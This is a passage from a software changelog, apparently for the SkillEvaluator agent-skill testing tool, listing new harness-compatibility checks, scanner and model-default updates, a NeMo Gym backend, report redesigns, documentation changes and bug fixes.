- Document measured real-provider saved-catalog scale separately from 5,000-entry
  in-memory qualification, as fixture-dependent examples rather than guarantees.
- `harness` results flag a project skill that has a same-named copy in a user-level
  skills folder the harness also reads (`*-USER-COPY`). Claude Code uses the user
  copy, Codex lists both, and the other harnesses use the project copy.
- `harness` results flag a skill whose description has nearly the same words as another
  skill's in the same folder (`*-LOOKALIKE`), with no embedding key. The model may route a
  request to the wrong one of the two.
- The `skillevaluator` agent skill now tells the agent to check for the CLI
  and, with the user's permission, install it when missing (`uv tool install`,
  `pipx`, pip in a Python 3.12-3.14 virtual environment, or `uvx`), and adds a
  CLI-missing Tier 3 case. The case's target skill is inlined in its prompt, so
  the installed skill folder carries no second `SKILL.md`.
- Canonical `comment-skill-checks.yml` reusable workflow and source template for
  the standard scored Tier 1 PR comment without hosted reports. It verifies the
  existing signed receipts and native evidence, reuses the shared report and
  comment helpers, and needs no Pages configuration or history branch. Future
  generated bundles include the template; archived bundles and the released
  onboarding CLI retain their existing hosted publisher setup.
- Each `harness` rule records a confidence level and, where behaviour changed
  between releases, the versions it applies to (shown with `-v`). `harness-check
  --harness-version codex=0.170.0` adds a note when you run a release other than
  the one a profile was verified on.
- `harness-check` takes the model setup some limits depend on: `--context-tokens`,
  `--custom-provider`, `--explicit-invocation` and `--headless` (a Claude Code
  skill with `allowed-tools` does not load headless).
- Plugin component rules: skill namespacing, Codex's plugin-skill cap and Agent
  Plugins hooks, Copilot CLI MCP server names, disabled plugins, and components a
  harness does not deliver.
- `harness-check` on a plugin folder shows which plugin formats each harness
  accepts (`.claude-plugin`, `.codex-plugin`, Copilot, Agent Plugins v1, Hermes
  `plugin.yaml`) and flags an empty plugin.
- `harness` rules for harness gates: Hermes `platforms` and OpenClaw
  `metadata.openclaw.requires`.
- `harness` rules for invocation fields: `disable-model-invocation`, Codex's
  `agents/openai.yaml` policy, `allowed-tools`, Claude Code-only fields and Hermes
  project trust. Tier 1 `schema` now reports fields outside the agentskills.io
  spec (LOW).
- `harness` rules for placeholders: price-like `$N` text that Claude Code and
  OpenCode replace with arguments (with line numbers), and `$ARGUMENTS` and
  `${CLAUDE_SKILL_DIR}`, which only Claude Code substitutes.
- `harness` rules for delivery limits: Claude Code's body cap, OpenCode's
  51,200-byte / 2,000-line reads and long lines, OpenClaw's whole-read and
  weighted result caps, Hermes's 100,000-character `skill_view` budget and Codex's
  ~10K-token shell-output cut. Tier 1 `schema` now reports `SKILL.md` size tiers
  (32 KiB LOW, 50 KiB MEDIUM, 256,000 bytes HIGH).
- The `harness` check measures a skill together with the skills installed beside
  it: list budgets (scaled by the context window), duplicate names and which copy
  each harness uses, and OpenClaw's prompt cap and compact list. A `catalog` line
  in the panel names the folder measured. Skills in separate folders are measured
  separately, and Copilot CLI and OpenCode get an advisory reload note.
- `harness` rules for where `SKILL.md` lives: casing, nested manifests, symlinked
  manifests and resources, OpenClaw symlink escapes, Codex scan depth, and files
  Hermes leaves out of its file list. Tier 1 `schema` now reports a symlinked or
  nested `SKILL.md` (MEDIUM), and the `skill.md` naming finding explains the
  macOS/Linux difference.
- `harness` rules for descriptions: missing or empty descriptions, Claude Code and
  Codex listing cuts, Copilot CLI's 1,024 UTF-16 unit limit, quotes escaped in the
  Copilot CLI and OpenClaw lists, and Hermes's 60-character listing; `-v` shows
  the description each harness lists. Tier 1 `schema` now reports a description
  over 1,024 UTF-16 units (MEDIUM) and no "Use when ..." trigger in its first 60
  characters (LOW).
- `harness` rules for frontmatter parsing: duplicate keys and tab indentation
  (strict YAML parsers drop the skill), a UTF-8 BOM (Codex), no front matter
  (Copilot CLI) and long custom frontmatter that never reaches the model. Tier 1
  `schema` now reports duplicate frontmatter keys (HIGH) and a UTF-8 BOM (MEDIUM).
- New `skillevaluator harness-check <skill>` command and a "Harness compatibility"
  panel after the Tier 1 results of `validate`: one line per harness with its most
  serious finding and an outcome label (`not found`, `rejected`, `listing
  shortened`, ...), then `+N more` and the note count; `-v` shows every finding
  with its fix. The checks line shows `! harness`, Tier 1 gets a `harness` summary
  line, and the result box names the harnesses that won't load the skill.
  `harness-check` always exits 0; `--json PATH` writes the block.
- New advisory Tier 1 `harness` check: for each agent harness (`claude-code`,
  `codex`, `copilot-cli`, `hermes`, `openclaw`, `opencode`) it reports whether the
  skill `loads`, is `degraded` or is `not_loaded`, from versioned profiles shipped
  with the package. It runs by default and is advisory under the default policy;
  custom policies may promote findings. It lists its findings in every report
  and adds a `harness_compatibility` block to JSON. `--harness
  codex,claude-code` narrows the harnesses and `--harness-profiles DIR` loads
  profiles from a directory. The first rules flag a skill installed outside the
  folders a harness scans.
- A separate four-case synthetic grader pilot adds forbidden-startup-write and
  root-search challenges with quoted/read-only and scoped controls, an independent
  label worksheet, content/source manifest and explicit security/Efficiency
  availability policy. Task Overall failures remain independent of composite
  scores. This diagnostic pilot establishes no all-metrics qualification,
  statistical representativeness, release approval or Jira acceptance;
  independent automated review is pending.
- Experimental `tier3 evaluate --backend nemo-gym` targets a native Gym task-folder
  interface. Public `nemo-gym==0.7.0` is incompatible; public source candidate
  `NVIDIA-NeMo/Gym@792fa142f58277aecff05d402061d647e9a92acf` exposes the required
  `TARGET` help interface but still needs independent native runtime qualification.
  CLI compatibility is checked before dataset generation or task staging, with bounded combined help output and process-group cleanup on timeout,
  interruption or overflow. Doctor no longer treats an installed version as runtime readiness.
  Specific Codex and Claude Code live runs are recorded on the pinned runtime.
  OpenCode currently fails during Gym agent setup before either arm starts.
  Broader agent/grading combinations, custom-Dockerfile runs and input-file
  handling still need independent qualification. The adapter's intended
  contract runs the Tier 3 cases on NeMo Gym instead
  of Harbor (`--backend harbor`, the default, is unchanged). The same
  `evals.json` cases are generated as task folders, and NeMo Gym's own
  orchestrator, agent harness (Codex, Claude Code, OpenCode) and Docker sandbox
  run them with the SkillEvaluator verifier. Its rollouts are written back as
  the usual trial results, so scores, lift, reports and `result.json` are
  shared; `result.json` records `execution_backend` with the NeMo Gym version.
  Gym runs as a separate pinned process (`SKILL_EVAL_NEMO_GYM_BIN`) because it
  needs Python 3.13.14 or later. Options the backend cannot honor (other
  environment modes, `--harbor-keep-jobs`, `--stop-on-pass`, ...)
  are rejected before anything runs, with no fallback to Harbor.
  `--timeout-multiplier`, `--copy-repo`, `harbor.agent_workdir` and
  `harbor.pre_agent_setup`, `skill_workspace.decoy_manifest` and
  `--custom-dockerfile-mode preserve`, `harbor.base_image_mode` and native
  `evals/harbor/` tasks work as on Harbor, and
  `tier3 doctor --backend nemo-gym` checks Gym readiness. When a Gym process group
  cannot be confirmed stopped after a timeout or interruption, no further arm starts
  beside it and the failure is reported. After a timeout, the failed run still keeps
  the scores of the arms that finished.
- Add four configurable quality rules to the `--quality-config` file. Each
  sets `points`, `message` and `suggestion` plus one setting, and `points: 0`
  turns it off:

  | Rule | Setting | Packaged value |
  | --- | --- | --- |
  | `efficiency.token_budget` | `max_tokens` | 5,000 |
  | `discoverability.description_too_short` | `min_chars` | 20 |
  | `discoverability.description_too_long` | `max_chars` | 200 |
  | `correctness.reserved_name` | `terms` | `anthropic`, `claude` |

  Please note - This change set moves hard coded values into the default
  quality config file, so scores, deductions and severities are unchanged,
  but the before/after `finding_id` will be different. A custom file from
  an earlier version keeps its digest; the packaged digest changes once.

- Tier 1 **Incomplete referenced artifact analysis (AE1)** findings from
  SkillSpector now say why SkillSpector stopped inspecting the file that a skill
  names. The suggestion names the file, its disposition and each reason
  SkillSpector gives, such as
  `static_parse_limit (static_patterns_tool_misuse)`, with any line and limits,
  and the finding's metadata records them under `skillspector_evidence` and
  `skillspector_occurrences`. The suggestion leaves out the run time and the
  time budget (`observed_seconds`, `limit_seconds`), which differ from run to
  run, so a finding keeps its `finding_id` from run to run; because the
  suggestion text is new, each AE1 `finding_id` changes once with this release.
  Before, the finding said only
  `Referenced artifact was not completely inspected`, and its reason had to be
  matched by hand against the incomplete-analysis error, which lists at most
  three rows. With SkillSpector before v2.12.0 the finding was
  titled `Unknown (AE1)` and told the user to make the file available although
  SkillSpector had read part of it. It now carries the rule's name and the
  reasons from the report's ledger rows for the file. Its check name, and so its
  SARIF rule ID, changes: a `severity_overrides` entry keyed on
  `SECURITY.Unknown (AE1)` must now use
  `SECURITY.Incomplete referenced artifact analysis (AE1)`. The JSON field
  `skillspector_reference_summary` counts the files and the lines that name them
  for every result, and a failed check shows the counts in one line of the
  terminal, Markdown and HTML reports. Severities and scan completeness are
  unchanged; a gate changes only where an override of `SECURITY.Unknown (AE1)`
  was what let the check pass.

- Tier 3 `validate-grader --qualification-policy FILE` supports explicit,
  assessment-only metric/class/category coverage and risk limits, provider-free
  preflight checks, retained not-run receipts for insufficient labels, final
  policy decisions and tracked verifier-source Git provenance. Correct expected
  abstentions demonstrate category coverage without supplying binary scored
  cases; evaluated report scope must match its selected assessment cases. The
  experimental example is opt-in and fails bundled-suite class coverage; it establishes no
  live reliability or release approval. Resource comparison metadata and HTML
  also explain that observed consumption includes task failures, lower usage
  alone does not establish better Efficiency or quality, pairing does not certify
  equal concurrency/budget or judge-model agreement, and reused telemetry is
  historical. Scoring, raw deltas and reuse eligibility are unchanged.

### Changed

- The `skillevaluator` agent skill now asks the user before installing the
  CLI, an extra or a missing scanner, using a provider key, spending on a Tier 3
  run or using `--env-mode local` (trusted skills only; it does not reuse the
  user's agent logins). It also asks for real tasks, outcomes and input files
  before writing eval cases, explains that Tier 3 needs its own provider key,
  and reports no verdict for a tier that could not run. Its own
  `evals/evals.json` gains nine cases (010-018) covering these prompts,
  including consent before cold scanner provisioning and writing a dataset from
  the user's requests; the implicit dataset case now expects clarification and
  accepts a labeled draft.
- The CI guide's recipe installs SkillSpector from the commit behind its release
  tag and checks the Gitleaks archive against the published SHA-256 before
  unpacking it, matching the repository's own workflows.
- The bundled `text-analyzer` example skill's description now says when to use it and
  lists sentence count and average word length, so Codex reads the skill before using it.
  The example's quality score is now 88.8/100 with 5 findings (was 86.2 with 6).
- The `nv_build` default model moves from `nvidia/nemotron-3-super-120b-a12b` to
  `nvidia/nemotron-3.5-lightning-30b-a3b`. NVIDIA Build retired the hosted endpoint
  for the Super model, so a run with no `llm-model` set answered HTTP 404 and the
  rubric and LLM security verification did not run. The same default applies to
  SkillSpector, the Tier 3 judge and NVIDIA Build local agents.
- The `skillevaluator` agent skill now tells the agent that a gateway key works
  through the `openai-compatible` provider, that a failed Tier 1 gate and a high
  quality grade are two separate results, and that `Publication eligibility:
  Incomplete` after a passing keyless run is expected.
- SkillSpector's default model on Anthropic and Bedrock moves from Claude Opus 5
  to Claude Opus 5.5 (`claude-opus-5-5`, `us.anthropic.claude-opus-5-5`), matching
  the chat default. SkillSpector 2.13.4 returns structured output for Claude 5.5;
  a scan on the native Anthropic API completed at full coverage.
- The HTTP 404 message for an unavailable LLM model now says the provider's default
  may not be callable with the key and points to `SKILL_EVAL_LLM_MODEL` (`llm-model`
  in the reusable workflow); `ci/README.md` notes the same.
- Update the managed SkillSpector scanner and Tier 1 CI image from 2.13.3 to
  the latest release, 2.13.4, with matching verified wheel and source hashes.
  This fixes false LP1 findings for scoped `allowed-tools` grants and improves
  recovery of malformed LLM responses. SkillSpector 2.13.4 can still report
  JSON files containing a `timeout` key as partial analysis; those scans
  remain incomplete rather than being treated as successful.

- The rubric judge's reference supplement budget is configurable through
  `SKILLEVALUATOR_RUBRIC_SUPPLEMENT_BYTES` and defaults to one mebibyte instead
  of 30,000 bytes, which a real linked guide graph outgrows. Required linked
  Markdown is bounded only by that budget, so a guide larger than an optional
  preview is collected whole; optional script and reference previews keep their
  own small per-file bound. The budget decides how many bytes of the skill's own
  guidance are collected, never which paths may be read: every reference is still
  confined to the skill's declared root by the same secure reader, and guidance
  that does not fit still stops the evaluation with an explicit unsafe-input
  finding rather than being dropped from the judge's prompt.

- The `default` policy no longer blocks a skill for its author attribution,
  because the Agent Skills baseline requires only `name` and `description`
  (#43). A missing `metadata.author` is now a LOW advisory, and a person, team,
  or organization name without an email (such as `NVIDIA cuOpt Team` or
  `Jane Doe (@jdoe)`) passes as an INFO `SCHEMA.author_without_email` finding.
  A malformed or unsafe value still fails `SCHEMA.author_format` at HIGH: a bare
  email or an email outside `Name <email@host>`, stray angle brackets, control
  or invisible formatting characters, no letters or digits, or more than 256
  characters. A policy with an `author_email_regex` still needs an email in
  that domain. Overlays on `default` that relied on the old HIGH author
  severities should set `SCHEMA.author_missing: high` and
  `SCHEMA.author_without_email: high`, or use `--profile registry`. The policy
  digest changes for every profile because it now includes
  `metadata_id_requirement`.
- Add the bundled `registry` profile (`--profile registry`) for registries with
  a publication contract. It requires `metadata.author` in
  `Name <email@host>` form and a valid `metadata.id`.
- Validate an optional `metadata.id` as an exact 1-64 character lowercase
  ASCII slug. A policy sets `identity.metadata_id_requirement` to `ignore`
  (the default), `recommend`, or `require`; an unknown value is an error. A
  collection run reports an ID declared by more than one skill, and `validate`
  on a catalog lists these in `catalog-summary.json` under
  `metadata_id_conflicts` (each sharing skill fails under `require`). Invalid and
  duplicate IDs are MEDIUM advisories unless the requirement is `require`, and
  the ID does not change local catalog identity. JSON reports include the
  active requirement under `policy.metadata_id_requirement`.
- Install Bandit with the base package, so `pip install skillevaluator` or
  `uv tool install skillevaluator` runs every default Tier 1 check without an
  extra. pip-audit, used only by the opt-in dependency audit
  (`--check dependency`), stays in the `security` extra. The Bandit install hint
  now says to reinstall SkillEvaluator.
- Install uv with the base package, so a plain `pip install skillevaluator` on
  a machine without uv can run the Tier 1 security check. Before, that run
  ended `INCOMPLETE` with "skillspector not installed", because the pinned,
  checksum-verified SkillSpector wheel is only run through `uv tool run`. A uv
  on `PATH` or an installed `skillspector` matching the pinned release is still
  used first, and SkillSpector stays out of SkillEvaluator's own dependencies. The public
  Docker image gains the same behavior: with network access its Tier 1 run now
  completes instead of ending `INCOMPLETE`.
- Root help shows the SkillEvaluator wordmark in more terminals: the
  one-line wordmark still needs 115 columns, 76-114 columns now get the same
  letters stacked (SKILL over EVALUATOR), and 60-75 columns get a two-row
  wordmark. Narrower terminals keep the plain title. A wordmark that the
  terminal's output encoding cannot print is skipped: gbk and big5hkscs lack
  the half blocks of the two-row one, so they get the plain title at 60-75
  columns.

- Standalone HTML reports use one NVIDIA presentation across all three tiers,
  with consistent typography, a green header, numbered Insights cards, and
  plugin evidence inside the relevant tier. Clickable tier cards replace the
  left sidebar and sticky mobile tier bar. Reports containing Tier 3 default
  to dark and other reports to light, instead of following the device theme;
  saved Light, Dark and System choices still take precedence. The renderer
  gives saved incomplete runs concise coverage and actions, with full errors
  in Diagnostics. Newly saved failed-run conclusions and recommendations
  keep their existing raw error text.
  Agents with diagnostic-only trial evidence are excluded from lift panels;
  their trial rows and canonical exports remain available.
  Overview links to complete Insights instead of repeating its cards; passive
  evidence and routine run provenance stay folded. Recorded native token and
  latency breakdowns are available under Trials without rerunning evaluations.
  The native header scale and visible tool versions, consolidated baseline
  comparison with Overall and partial-comparison details, clickable agent
  scorecards, and Harbor results/analysis actions are retained. Empty primary
  viewer metadata no longer hides usable recorded summary links.
  Full Tier 3 downloads preserve the recorded canonical payload; HTML JSON
  snapshots add supplied plugin evidence. CLI JSON validator rows now include
  a recorded boolean `optional_skip`, which the retained JSON reader
  round-trips without changing gate policy. Shared plugin composition supplies
  static and retained runtime evidence before the HTML template renders.
  Recorded Harbor upload links survive saved-run regeneration. The renderer
  version sits beside SkillEvaluator, scanner versions appear in Tier 1, and
  the aligned desktop report is slightly wider. Long scanner versions wrap
  within mobile tiles. Tier verdict chips and status badges keep at least 4.5:1
  text contrast in the light and dark themes.
- HTML Overview combines execution status, scored/unscored coverage and the
  recorded next action. The baseline comparison stays open with its scores,
  lift and Overall visible; signals and reasoning use adjacent disclosures.
  Compact Definition disclosures beneath each dimension name explain the metric,
  including unavailable scores and no-JavaScript viewing, without repeating its
  definition in a separate guide or the Reasoning column.
  Native agent cards, versions and typography remain. Dataset diagnostics
  share exact structured explanations within an attempt and status while
  retaining every assertion, requirement and evidence association. Missing
  pass@k case outcomes show N/A alongside retained attempt counts; measured
  zero success remains 0%. Harbor actions use concise recorded labels and
  retain exact job identities in Diagnostics.
- HTML can display optional retained native dependency completeness,
  composition/ablation, Harbor delivery status, provider refusal/mixed-model
  comparison basis, and recovery notes. Active warnings stay visible; routine
  evidence is folded in the relevant view with local omission and shortening
  notices. These are passive display fields, not new backend coverage;
  hook/canary runtime summaries still need separate producer integration.
  Public recovery, MCP and comparison projections remain. No scoring, gate,
  CLI, canonical payload or newly produced insight behavior changes.
- Embedded HTML JSON uses compact whitespace and charts receive only their
  consumed data. Charts initialize for visible views after applying the theme,
  reuse instances, and prepare closed views synchronously for print. Print
  includes retained Dataset cases hidden by screen filters and restores the
  screen's disclosure and filter state afterward. Downloads preserve the
  retained snapshot and existing safety bounds.

### Documentation

- The Tier 1 validation guide now says that a PowerShell backtick before a
  space does not count as a quoted or escaped space for the SkillSpector
  missing-reference line check, so a labelled line such as
  ``**Note:** run setup` h*.ps1`` passes when `setup helper.ps1` is left out.
- The agent skill guide explicitly installs the CLI before the first check,
  so its setup flow also works with skill versions that do not bootstrap it.

- The CI guide's `jq` quality gate fails when a report has no quality score
  (it passed before) and checks every skill's report in a folder run.
- The CI guide's GitHub Actions recipe pins each action to a commit SHA, as the
  repository's own workflows do.
- The CI guide's troubleshooting note for an `incomplete` status no longer
  says SkillEvaluator never installs the scanners. The first Tier 1 run
  downloads pinned SkillSpector and Gitleaks releases when they are missing, so
  the note now points to network access, and it says a missing Semgrep counts
  only when `SKILLEVALUATOR_REQUIRE_SEMGREP=1` is set.

- "Evaluate Skills from Your Agent" is shorter and visual: a how-it-works diagram,
  install steps that start with `npx skills add NVIDIA/SkillEvaluator` (with Claude
  Code and Codex examples), the two ways to call the skill (just ask, or by name)
  and an example session. Installing the CLI yourself, provider keys, live
  evaluation and sandbox notes moved into collapsed sections.
- The starter walkthrough identifies the PASS message as the success summary;
  the runner's final line gives the report and editable-starter directory.

- The README's Tier 1 row now covers harness compatibility and links to the
  `harness` check.
- The `nv_build` documentation names `nvidia/nemotron-3.5-lightning-30b-a3b`
  (Nemotron 3.5 Lightning) as the default model in the configuration guide,
  environment variables reference, CLI reference, agents and sandboxes guide
  and Tier 3 live evaluation guide, and the runnable `--agent-model` examples
  use it. This entry covers the documentation only; the runtime default change
  ships separately.
- `THIRD_PARTY_NOTICES.md` lists Bandit under the base dependencies. It has
  been installed with the base package since it moved out of the `security`
  extra, but the notice still sat in the Security row, which now lists
  pip-audit only.
- New **Harness Check** docs page: what `skillevaluator harness-check` reports
  and how to read its panel, with real output, the detailed view and how to fix
  findings, what the rules check, the harnesses it covers, and how to run it on
  its own or inside `validate`, the JSON block, and when the check helps. The
  Tier 1 guide and the CLI reference link to it.
  Clarify description rejection versus truncation, invocation-specific argument
  substitution, folder-symlink target limits, and validation report/gate defaults.
  Qualify the CI policy behavior and static loader predictions in the new FAQ.
- The README opens with a three-column **Get started** section: run the CLI
  directly (`pip install skillevaluator`, with `uv tool install skillevaluator`
  in a collapsed section, then `skillevaluator validate ./my-skill --tiers 1`),
  add checks to your repository with `skillevaluator ci init`, or install the
  agent skill with `npx skills add NVIDIA/SkillEvaluator`. Each column links to
  its guide on docs.nvidia.com. The CI column starts by saying what the template
  does: it checks every skill change, with no evaluation code to maintain.
  Under the table, a harness check highlight gives the
  `skillevaluator harness-check ./my-skill` command, an example result with one
  line per harness, and links to the Harness Check page and to live evaluation.
  The intro now mentions plugins. The README word limit in the packaging test
  goes from 1,100 to 1,200 to fit the example.
- The README header is centred: the wordmark is the page title, followed by a
  one-line tagline and the badge row. The separate text title is gone.
- The README badge row adds GitHub **Stars** and **Forks** badges that show the
  live counts.
- The README's **Get started** section now installs first
  (`pip install skillevaluator`, with `uv tool install` and a clone-and-`uv run`
  path in a collapsed section) and then shows three ways to use it, each under a
  header card: the CLI, the CI template, or the agent skill. The CLI column gives
  the `--tiers 1` check that needs no LLM key and the all-tiers run with a free
  NVIDIA Build key. The harness check heading is shorter, with its three points
  (no LLM, no key, no agent run) on their own line. **Quickstart** is now two
  steps: `skillevaluator quality-check ./my-skill` without a key, then
  `skillevaluator validate ./my-skill` with a free NVIDIA Build key for all
  three tiers.

- A new Metrics Reference page defines every number the CLI, HTML report, JSON
  report and `BENCHMARK.md` show: the six Tier 3 evaluator signals, the five
  dimensions, the Overall Score, Skill Lift, pass@k and the Tier 1 Quality
  Score. Each entry gives what the number measures, its formula as the source
  implements it, its range and units, the deterministic checks or LLM judges
  that produce its input data, and the JSON keys needed to recompute it. It
  marks which values carry LLM judge variance, describes the pass-rate Wilson
  intervals, `validate-grader`, the dataset-sufficiency label and the opt-in
  judge character facts, and states that no inter-rater agreement study against
  human-labeled trajectories has been published. Tier 1 validation, Tier 3 live
  evaluation and the reports page link to it. A regression test parses the
  constants, thresholds, weights and deduction sizes out of the page and
  asserts them against the live values in `constants.py`,
  `tier3/dataset_sufficiency.py`, the default quality config and the bundled
  grader suite, so retuning any of them fails CI instead of rotting the page.

- The eval dataset docs now say that a template prompt calls every bare
  `SKILL.md` in the skill's description `my SKILL.md` only when the
  description reads, opens, loads, consults or follows `SKILL.md`, or
  otherwise points at the skill's own `SKILL.md` as a prompt `tier3 validate`
  warns about would. Once one `SKILL.md` counts, every bare `SKILL.md` in the
  description is renamed, even one after "a" or "the following", one before
  a format noun or one before `in ./pdf-tools`. Reading does not count when
  `in`, `of`, `from`, `under` or `inside` comes right after `SKILL.md`,
  unless the skill itself follows (`the skill`, `the installed skill`,
  `its own skill` or the skill's name), as in `in ./pdf-tools` or `in full`.
  Other place words, such as `at` or `within`, do not count. The docs said
  any `SKILL.md` in the description was renamed, but "Validates `SKILL.md`
  frontmatter fields" and "Reads `SKILL.md` files" keep their `SKILL.md`, and
  "Keeps `<name>/SKILL.md` in sync" gets the generic task "handle a typical
  request".

- The Tier 3 live evaluation guide said that `skillevaluator tier3 ./my-skill`
  and `tier3 init-harbor-task` reject an empty `expected_output`. They reject
  it only in a `{"skill_name", "evals"}` dataset. A flat dataset (a JSON or
  YAML list, `{"cases": [...]}`, or any `evals.jsonl`) is legacy: there an
  empty or whitespace-only `expected_output` or `ground_truth` is accepted and
  makes `accuracy` and `goal_accuracy` N/A.

- Reports & Results now covers a failed Tier 3 run whose budget left planned
  attempts not run. Its JSON `tier3` object and full Tier 3 download record
  `incomplete` and leave `summary.overall_lift` null, even when the best agent
  has a lift. Its **Tier 3 quality** status reads **Incomplete**, while its
  Tier 3 tile reads **Changes required**, or **Failed (advisory)** when Tier 3
  is advisory. The page said that HTML displays a failed run as
  **Changes required**, or **Failed (advisory)** when Tier 3 is advisory, and
  that both payloads keep the best agent's lift.

### Fixed

- Script lint measures control-flow nesting without recursively walking expression
  nodes, so valid long operator or attribute chains no longer abort advisory
  checks for that script and subsequent files.

- GitLab JUnit collection includes nested skill folders in catalog reports.
- Tier 3 OpenCode with-skill trials no longer exit 1 with `EPIPE: broken pipe, write` after a
  finished answer (#757). OpenCode's snapshot passed the workspace file list to
  `git check-ignore --stdin` for a `/workspace/.git` that does not exist, and git could exit before
  reading it. The baseline's empty workspace skipped that call. OpenCode trials now run with
  `"snapshot": false`; a job's `opencode_config` can turn it back on.
- API caller now percent-encodes scalar OpenAPI path values as individual segments and rejects `.` and `..` values with a JSON input error.
- The calculator reference skill converts negative values (`-40 celsius to fahrenheit`) and takes negative
  percentages, and no longer answers `10% of 50 + 5` with `Result: 5` by ignoring the rest of the input.
  Such input, and a malformed number like `1.2.3 km to miles`, now gets the usual `Error:` line instead
  of a wrong result or a traceback.
- Direct Tier 1 validates the target, selected checks and LLM configuration before
  preparing scanners, so configuration errors do not trigger downloads or stdout noise.
- Documentation-only CI follows imports through collected test modules and
  package initializers, so dependent documentation assertions are included.
- The text-analyzer reference skill no longer lists punctuation-only tokens as top words. An ellipsis
  (`...`) was counted as the empty word `""` and a dash (`-`) as a word, pushing real words out of the top 5.
- The Tier 1 PII scan no longer stalls on a long identifier before an IPv4-shaped value. A line with a
  30-letter name followed by `= "8.8.0.8"` took about a minute to scan, and every further letter doubled that.
- On Windows, stopping a Tier 3 Harbor run no longer fails with `Harbor process-tree cleanup could not be
  confirmed` when `taskkill` needs more than 5 seconds. It now gets up to 30 seconds, so the tree is stopped
  and the run's own timeout or output-limit error is reported. A second Ctrl+C still ends that wait early,
  and the cleanup is then reported as unconfirmed.
- Keep Steps per Eval Case chart labels readable for long case IDs while preserving full IDs in hover tooltips.
- Negative controls with complete, confirmed skill non-use report wrong answers as task outcomes instead of recommending skill edits; truncated or recovered attempt evidence cannot establish complete non-use.
- Repeated negative-case task outcomes share one advice item, retain task-failure wording and avoid describing passing attempts as lost, keeping distinct skill fixes visible.
- Partial Tier 3 evidence is retained only for valid reward identities and attempt
  coverage. Corrupt rewards or duplicate attempts still suppress arm scores;
  incomplete cases are reported as unresolved instead of failed.

- Partially executed evaluation arms retain scored attempts and per-arm scores without treating missing attempts as failures or enabling aggregate comparisons.
- Script lint now runs advisory AST checks on Python files with one leading UTF-8 BOM.
- Task-list descriptions containing status words retain their text and pending status after reload.
- Failed Tier 3 arms retain scored and errored trial activation diagnostics without restoring aggregate quality or lift, or double-counting token usage.
- Budget-limited Tier 3 coverage checks retain admitted attempt ordinals, avoiding false missing/excess errors when a denied slot leaves a gap.
- HTML reports retain budget context for fully budget-denied runs without
  restoring untrusted score evidence.
- A trial where the agent runs the skill's own name as a shell command (for example
  `text-analyzer input.txt`, `command not found`) is now scored as the agent's tool
  choice instead of an undeclared environment dependency, unless the skill declares a
  tool by that name.
- Fully budget-denied runs exit successfully and finish progress without an
  execution error, while retaining skipped arms and an incomplete quality verdict.
- `--backend nemo-gym` no longer rejects a malformed `evals/environment/mcp_servers.toml`
  as "not supported". As on Harbor, the parse error is logged and the run continues
  without MCP servers; a file that declares servers is still rejected.
- The Tier 3 execution backends table and the NeMo Gym section below it state the live
  status of `--backend nemo-gym`: Codex and Claude Code have completed live runs on the
  pinned Gym, and OpenCode currently fails in Gym's agent setup. The section also
  names the policy endpoint settings Claude Code reads.
- `--backend nemo-gym` now hides only credentials in progress lines, `gym.log`
  and errors. Provider, model and base-URL names stay readable, as on Harbor.
- `--backend nemo-gym` no longer writes a second `[verifier.env]` table into a
  native task's `task.toml` when its header has a trailing comment, extra spaces
  or no final newline. The duplicate table made the file fail to parse.
- Benchmark methodology describes the Overall row's shared comparison basis
  rather than the headline with-skill score, in Tier 3 and publication cards.
- BENCHMARK cards explain the required with-skill goal and security case checks
- HTML reports explain the required with-skill goal and security case checks
  that can fail quality even when all dimensions pass.
- `--backend nemo-gym` with `SKILL_EVAL_NEMO_GYM_MODEL_URL` set now requires a
  model (`--model`, `--agent-model` or `harbor.agents.<agent>.model`) before the
  run starts. It no longer sends the evaluator provider's default model name to
  that endpoint.
- Make the directory-snapshot mutation test independent of filesystem timestamp
  granularity while preserving the late-entry race.
- Make the MCP-staging restored-mtime race regression independent of filesystem
  clock granularity by modeling an advanced ctime.
- HTML reports preserve successful execution when Tier 3 quality fails, avoiding
  spurious notices that other execution failures need attention.
- Make the same-inode read-race regression use an observable mtime change without
  depending on filesystem clock granularity.
- Make the onboarding URL-rewrite test use its temporary global Git config even
  when the caller sets `GIT_CONFIG_GLOBAL`.
- Model a changed ctime explicitly in the restored-mtime summary regression so
  it does not depend on two writes crossing a filesystem clock tick.
- Terminal quality headlines and check-count comparisons exclude execution-failed arms.
  Multi-agent summaries also withhold a failed agent's quality headline, and the
  `RUN QUALITY VERDICT` line no longer reads that agent: an agent that failed
  cannot make the run PASS, and a run where no agent can be read reads
  INCOMPLETE with a reason that names the arm that failed (with-skill, baseline
  or both). A baseline-only multi-agent run (`--skip-with-skill`) prints no run
  verdict instead of PASS.
- The Tier 2 scale guide names the fixed 8 MiB selected-manifest input budget
  and 1 MiB per-manifest limit, including in description-only embedding mode.
- Saved Tier 2 catalogs use compact JSON so indentation no longer rejects dense
  indexes that fit the unchanged 32 MiB file limit. Vector values and catalog
  compatibility are unchanged.
- `doctor` and `health-check` on a base install (without the `tier3` extra) now
  say to install `skillevaluator[tier3]` for the live evaluation check instead
  of failing with a `ModuleNotFoundError` traceback. `--tier all` still reports
  Tiers 1 and 2 first.
- `evaluate` and `tier3 evaluate` on a base install (without the `tier3` extra)
  now say to install `skillevaluator[tier3]` instead of printing only
  `Error: No module named 'harbor'`.
- Tier 3 benchmark headlines use the completed agent's quality verdict, matching
  the Tier 3 status row even when another agent fails execution.
- Tier 3 benchmark cards say **No complete agent result** instead of claiming a
  completed-agent verdict when no agent has complete evidence.
- Arms fully denied by a run budget are reported as not run instead of failed
  empty Harbor jobs. Budget-partial runs remain incomplete without an execution
  error when all admitted attempts succeed, including stop-on-pass runs. Reused
  baselines are not promoted to overall scores when with-skill attempts are
  budget-denied. Explicit non-budget omissions still fail attempt coverage checks.
- Hermes `harness` results no longer say Hermes uses one of two same-named
  skills (`HM-DUP-NAME`): Hermes lists both, and the model sees both bodies.
- Claude Code `harness` results count `when_to_use` toward the 1,536-character
  listing cut (`CC-DESC-CUT`): Claude Code lists `<description> - <when_to_use>`
  and cuts that whole text, so a long `when_to_use` loses its end.
- Claude Code `harness` results note skill fields whose value Claude Code ignores
  (`CC-FIELD-VALUE`): an `effort` other than low, medium, high, xhigh, max or a number,
  a `shell` other than bash or powershell, `background` without `context: fork`, and
  `maxTurns`. The skill still loads.
- `validate`'s Tier 1 "what to fix" lists each critical or high finding of a failed
  check, not only the first: a security scan with several SkillSpector findings
  shows them one per line, up to three, then "+N more in detailed reports".
- `validate` on a folder of skills no longer says "security didn't run: skillspector not
  installed" when SkillSpector ran but a file reference in the skill didn't resolve, which
  a folder run counts as an incomplete scan. The scanners row now shows
